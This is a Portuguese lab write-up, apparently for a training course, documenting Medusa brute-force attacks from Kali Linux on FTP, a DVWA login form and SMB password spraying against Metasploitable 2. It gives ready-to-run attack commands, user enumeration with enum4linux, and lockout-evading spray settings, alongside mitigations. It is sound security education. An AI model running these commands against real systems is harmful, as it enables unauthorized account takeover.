# Ataques de Força Bruta com Medusa e Kali Linux

🌐 **Idioma / Language:** **Português** · [English](README.md)

Projeto prático do desafio **"Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux"** (DIO).
O objetivo é montar um laboratório isolado, simular ataques de força bruta em diferentes serviços
(**FTP**, **formulário web / DVWA** e **SMB com password spraying**) usando o **Medusa** no **Kali Linux**,
e documentar os testes junto das medidas de mitigação.

> ⚠️ **Aviso legal e ético**
> Todos os testes foram feitos em um **laboratório próprio e isolado** (rede *host-only*), contra máquinas
> propositalmente vulneráveis (Metasploitable 2 / DVWA). Executar ataques de força bruta contra sistemas de
> terceiros **sem autorização por escrito é crime**. Use este material apenas para estudo em ambiente controlado.

---

## Sumário

- [Objetivo](#objetivo)
- [Ambiente do laboratório](#ambiente-do-laboratório)
- [Ferramentas utilizadas](#ferramentas-utilizadas)
- [Conceitos](#conceitos)
- [Wordlists](#wordlists)
- [Cenário 1 — Força bruta em FTP](#cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Formulário web (DVWA)](#cenário-2--formulário-web-dvwa)
- [Cenário 3 — Password spraying em SMB](#cenário-3--password-spraying-em-smb)
- [Medidas de mitigação](#medidas-de-mitigação)
- [Aprendizados](#aprendizados)
- [Referências](#referências)

---

## Objetivo

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB).
- Usar o **Kali Linux** e o **Medusa** para auditoria de senhas em ambiente controlado.
- Documentar o processo técnico de forma clara e reproduzível.
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação.

---

## Ambiente do laboratório

Duas máquinas virtuais no **VirtualBox**, ligadas por uma **rede somente host (Host-Only)**, isoladas da
internet e da rede real.

| VM | Papel | Observações |
|---|---|---|
| **Kali Linux** | Atacante | De onde rodam Nmap, Medusa, enum4linux, etc. |
| **Metasploitable 2** | Alvo | Linux propositalmente vulnerável (Rapid7); inclui o DVWA |

```
┌──────────────────────┐        rede Host-Only        ┌────────────────────────────┐
│      Kali Linux      │  192.168.56.x (isolada)      │      Metasploitable 2      │
│   (atacante)         │ ───────────────────────────► │   (alvo)  192.168.56.101   │
│  Medusa / Nmap / ... │                              │   FTP · DVWA · SMB · ...   │
└──────────────────────┘                              └────────────────────────────┘
```

**Credenciais padrão usadas no lab:**

- Metasploitable 2: `msfadmin` / `msfadmin` (também existem `user:user`, `service:service`, etc.)
- Kali Linux: `kali` / `kali`

A Metasploitable 2 é distribuída como um disco pronto (`.vmdk`): no VirtualBox basta criar uma VM e apontar
para o disco existente. A rede das duas VMs foi configurada no mesmo adaptador **Host-Only**, para que elas
conversem entre si sem acesso externo.

---

## Ferramentas utilizadas

| Ferramenta | Para que serve |
|---|---|
| **Medusa** | Brute force de login *online*, modular e paralelo (FTP, HTTP, SMB, SSH, etc.) |
| **Nmap** | Descoberta de hosts, portas e versões de serviço |
| **enum4linux** | Enumeração de informações via SMB (usuários, shares, grupos) |
| **smbclient** | Cliente SMB, usado para validar o acesso obtido |
| **ftp** | Cliente FTP, usado para validar o acesso obtido |

---

## Conceitos

**Força bruta** é a tentativa automatizada de descobrir uma senha testando várias combinações. Não depende de
uma vulnerabilidade do sistema, e sim da **fragilidade das senhas**. Variações:

- **Ataque de dicionário** — testa senhas de uma *wordlist*.
- **Força bruta pura** — testa todas as combinações possíveis (inviável conforme o tamanho da senha).
- **Ataque híbrido** — parte de uma wordlist e aplica variações (*mangling rules*) ou junta listas.
- **Password spraying** — testa **poucas senhas** comuns em **muitos usuários**, para **evitar o bloqueio** por
  tentativas (o inverso do brute force tradicional).

---

## Wordlists

Para os testes foram usadas listas **pequenas e direcionadas**, o suficiente para encontrar as credenciais
fracas do laboratório sem demora:

| Arquivo | Conteúdo |
|---|---|
| `usuarios.txt` | Usuários comuns e contas padrão da Metasploitable |
| `senhas-pequena.txt` | Poucas senhas (as credenciais do lab + senhas fracas clássicas) |
| `senhas-media.txt` | Senhas comuns de verdade (dezenas/centenas) |
| `smb_users.txt` | Usuários obtidos na enumeração SMB (ver Cenário 3) |
| `senhas_spray.txt` | Poucas senhas para o password spraying |

---

## Cenário 1 — Força bruta em FTP

Ataque direto ao serviço **FTP (porta 21)** da Metasploitable.

**1. Testar conectividade e reconhecer o alvo**

```bash
ping -c 4 192.168.56.101
nmap -n -sV -p 21,22,80,139,445 192.168.56.101
```

> Observação: a flag `-n` (não resolver DNS) foi usada para contornar um bug de travamento do Nmap 7.991.

**2. Confirmar o serviço FTP manualmente**

```bash
ftp 192.168.56.101
```

**3. Ataque de força bruta com Medusa**

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas-pequena.txt -M ftp -t 6 -f
```

| Flag | Significado |
|---|---|
| `-h` | Host alvo |
| `-U` / `-P` | Lista de usuários / lista de senhas |
| `-M ftp` | Módulo do serviço (FTP) |
| `-t 6` | 6 tentativas em paralelo |
| `-f` | Para assim que encontrar um login válido |

**4. Resultado**

O Medusa marcou um `ACCOUNT FOUND` com uma credencial válida. Validação do acesso:

```bash
ftp 192.168.56.101
# informar o usuário e a senha descobertos
```

---

## Cenário 2 — Formulário web (DVWA)

Automação de tentativas de login no **DVWA** (Damn Vulnerable Web Application), hospedado na Metasploitable.

### Entendendo o comportamento do formulário

Usando o **console do desenvolvedor (F12) → aba Network**, ao enviar um login observa-se:

- Uma requisição **POST** para `/dvwa/login.php`, com os campos `username`, `password` e `Login`.
- Em **Request**, dá para ver a tentativa enviada ao back-end (usuário, senha e o botão Login).
- A resposta vem com status **302**.

O Medusa usa o **texto da resposta** como indicador: ele procura a frase de falha (`Login failed`). Se a
resposta **contém** a frase, o login falhou; se **não contém**, ele considera o login bem-sucedido.

### Ataque com Medusa

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas-pequena.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL:Login failed' -t 6
```

| Parâmetro | Significado |
|---|---|
| `-M http` | Módulo HTTP |
| `PAGE` | Página alvo do formulário |
| `FORM` | Campos enviados, com `^USER^` e `^PASS^` substituídos pelas wordlists |
| `FAIL` | Texto que indica falha de login |

Para ver as opções que o módulo aceita: `medusa -M http -q`.

### Resultado

O ataque retornou **SUCCESS**, e o primeiro login válido confirmado foi **usuário `user` / senha `password`**:

```
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: password [SUCCESS]
```

---

## Cenário 3 — Password spraying em SMB

Cenário simulado: o atacante **já obteve acesso interno à rede** (por exemplo, via phishing) e descobriu um
**SMB ativo**. O objetivo é descobrir os usuários do sistema e testar senhas fracas de forma **discreta**, sem
bloquear contas — ou seja, **password spraying**.

> **SMB (Server Message Block)** é o protocolo de compartilhamento de arquivos, impressoras e autenticação em
> redes. No Linux, sua implementação é o **Samba**. Mal configurado, é um ponto crítico de vulnerabilidade.

**1. Enumeração de usuários com enum4linux (usa SMB)**

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```

Na seção de **users** do relatório estão os alvos. Os usuários encontrados foram salvos em `smb_users.txt`.

**2. Password spraying com Medusa (módulo smbnt)**

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

| Flag | Significado |
|---|---|
| `-M smbnt` | Módulo do serviço SMB |
| `-t 2` | Poucas threads por host (discreto, para não bloquear contas) |
| `-T 50` | Hosts testados em paralelo |

**3. Resultado**

```
ACCOUNT FOUND: [smbnt] User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

**4. Validação do acesso**

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

O comando listou os **compartilhamentos** disponíveis, confirmando que o acesso é real.

---

## Medidas de mitigação

As falhas exploradas acima são evitadas com práticas básicas de segurança:

- **Senhas fortes e únicas** — eliminam dicionário e spraying; usar gerenciador de senhas.
- **Bloqueio após tentativas** — travar temporariamente conta/IP após X logins falhos.
- **Autenticação multifator (MFA/2FA)** — mesmo com a senha vazada, falta o segundo fator.
- **Monitoramento de logs** — detectar muitas falhas de login (padrão de brute force / spraying).
- **Segmentação de rede** — limitar o alcance de quem entra na rede interna.
- **Desativar/limitar serviços expostos** — não deixar FTP, SMB, etc. acessíveis sem necessidade.
- **Auditorias regulares** — revisar configurações e credenciais periodicamente.

> A segurança falha quando **o básico é ignorado**.

---

## Aprendizados

- Força bruta explora **senhas fracas**, não necessariamente falhas do software.
- Cada serviço tem seu módulo no Medusa (`ftp`, `web-form`, `smbnt`, `ssh`, …) e seu próprio comportamento.
- Em formulários web, é essencial entender **o que a aplicação responde** (status, redirecionamento e o texto
  de falha) antes de montar o ataque — é esse texto (`FAIL`) que o Medusa usa para decidir sucesso ou falha.
- O **password spraying** é mais furtivo que o brute force clássico, pois evita o bloqueio de contas.
- A **enumeração** (enum4linux) é a etapa que torna o spraying eficiente: primeiro descobrir *quem* existe,
  depois testar poucas senhas.

---

## Resumo das aulas (teoria do módulo)

Breve recapitulação do conteúdo teórico visto no módulo, que embasou a parte prática.

**Protocolos de autenticação** — definem como o sistema confirma a identidade e influenciam o quanto ele está
exposto a brute force:

- **Stateless** — envia as credenciais a cada requisição; mais vulnerável e pouco usado.
- **Stateful** — login uma única vez, depois um identificador de sessão ("ticket"); o ponto fraco é o
  formulário de login inicial (protege-se com CAPTCHA e 2FA).
- **Federada** — delega a autenticação a um provedor confiável ("entrar com o Google"); uma das formas mais
  seguras.

**Tipos de ataque de força bruta:**

- **Dicionário** — testa senhas de uma wordlist.
- **Força bruta pura (permutação)** — testa todas as combinações; inviável conforme o tamanho da senha
  (6 caracteres já geram ~50 bilhões de possibilidades).
- **Híbrido** — parte de uma wordlist e aplica *mangling rules* (variações como `senha` → `S3nha`) ou junção de
  listas (ex.: nomes + anos); alto índice de sucesso.
- **Password spraying** — poucas senhas comuns contra muitos usuários, para evitar o bloqueio por tentativas.

**Ferramentas vistas:**

- **Kali Linux** — distribuição voltada a pentest, com as ferramentas já instaladas.
- **Medusa** — brute force de login *online*, modular e paralelo (foco do módulo).
- **Hydra** — equivalente ao Medusa, a mais conhecida.
- **Ncrack** — brute force de autenticação em rede, feita pela equipe do Nmap.
- **John the Ripper** — quebra de senhas *offline* (ataca hashes, não serviços).
- **WPScan** — scanner de segurança para sites WordPress.
- **Patator** — brute force multiuso em Python, muito configurável.

**Ambiente de testes** — laboratório com Kali (atacante) e Metasploitable 2 (alvo) em rede host-only isolada,
usando *snapshots* do VirtualBox para restaurar o estado limpo entre os testes.

---

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap – Manual Oficial](https://nmap.org/book/)
